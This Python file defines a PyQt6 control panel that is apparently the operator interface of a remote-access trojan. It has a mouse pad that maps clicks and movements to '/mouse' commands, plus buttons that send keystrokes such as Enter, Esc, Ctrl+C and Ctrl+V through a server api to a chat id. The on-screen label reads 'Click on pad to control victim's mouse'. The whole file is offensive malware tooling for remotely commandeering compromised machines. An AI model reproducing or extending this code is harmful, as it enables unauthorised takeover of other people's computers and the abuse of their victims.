from PyQt6.QtWidgets import QWidget, QVBoxLayout, QHBoxLayout, QPushButton, QLabel
from PyQt6.QtCore import Qt, pyqtSignal
from PyQt6.QtGui import QMouseEvent
from server import api

class MousePad(QWidget):
    clicked = pyqtSignal(int, int, str)

    def __init__(self, chat_getter):
        super().__init__()
        self.chat_getter = chat_getter
        self.setMinimumSize(640, 360)
        self.setStyleSheet("background:#111; border:1px solid #444;")

    def mousePressEvent(self, e: QMouseEvent):
        cid = self.chat_getter()
        if not cid:
            return
        w, h = self.width(), self.height()
        x = int(e.position().x() / w * 1920)
        y = int(e.position().y() / h * 1080)
        btn = "left" if e.button() == Qt.MouseButton.LeftButton else "right"
        api.send(cid, f"/mouse {x} {y} {btn}")

    def mouseMoveEvent(self, e: QMouseEvent):
        cid = self.chat_getter()
        if not cid:
            return
        w, h = self.width(), self.height()
        x = int(e.position().x() / w * 1920)
        y = int(e.position().y() / h * 1080)
        api.send(cid, f"/mouse {x} {y}")

class ControlPanel(QWidget):
    def __init__(self, chat_getter):
        super().__init__()
        self.chat_getter = chat_getter
        lay = QVBoxLayout(self)
        self.pad = MousePad(chat_getter)
        lay.addWidget(QLabel("Click on pad to control victim's mouse"))
        lay.addWidget(self.pad)

        row = QHBoxLayout()
        for label, cmd in [
            ("Enter", "/key enter"),
            ("Esc", "/key esc"),
            ("Ctrl+C", "/key ctrl+c"),
            ("Ctrl+V", "/key ctrl+v"),
        ]:
            b = QPushButton(label)
            b.clicked.connect(lambda _, c=cmd: self._send(c))
            row.addWidget(b)
        lay.addLayout(row)

    def _send(self, cmd: str):
        cid = self.chat_getter()
        if cid:
            api.send(cid, cmd)
